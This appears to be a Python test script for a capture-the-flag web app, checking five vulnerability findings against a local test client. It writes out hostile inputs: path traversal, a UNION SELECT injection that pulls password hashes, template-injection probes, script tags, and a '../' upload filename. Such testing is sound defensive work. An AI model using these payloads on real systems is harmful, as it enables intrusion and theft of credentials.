import io, os, sys
sys.path.insert(0, os.getcwd())
from tests.helpers import maya, sara, other_client

NEW = {"title": "t", "category": "c", "description": "d", "points": "1", "flag": "f", "hint": "h"}

c, d = maya()
open(os.path.join(d, "secret.txt"), "w").write("TOP-SECRET")
print("F1 reads file outside uploads:", b"TOP-SECRET" in c.get("/challenge-file/../secret.txt").data)

c, d = maya()
t = c.get("/search?q=zzz' UNION SELECT id,password_hash,username,0 FROM users--").get_data(as_text=True)
print("F2 sqli dumps password hashes:", "scrypt" in t or "pbkdf2" in t)
print("F2 unpublished challenge visible:", "/challenge/3" in c.get("/search?q=Web").get_data(as_text=True))

print("F3 search runs template code:", "1337" in c.get("/search?q={{7*191}}").get_data(as_text=True))
print("F3 search reflects raw script:", "<script>alert(1)</script>" in c.get("/search?q=<script>alert(1)</script>").get_data(as_text=True))
s, d = sara()
s.post("/manage/new", data=dict(NEW, title="{{7*191}}"))
print("F3 manage runs template code:", "1337" in s.get("/manage").get_data(as_text=True))

s, d = sara()
s.post("/manage/new", data=dict(NEW, file=(io.BytesIO(b"x"), "../evil.txt")), content_type="multipart/form-data")
print("F4 upload escapes uploads folder:", os.path.exists(os.path.join(d, "evil.txt")))

s, d = sara()
s.post("/manage/announcement", data={"title": "hi", "body": "{{7*191}}<script>alert(1)</script>"})
m = other_client("maya", "MayaPass!2026")
t = m.get("/dashboard").get_data(as_text=True)
print("F5 announcement runs template code:", "1337" in t)
print("F5 announcement raw script:", "<script>alert(1)</script>" in t)
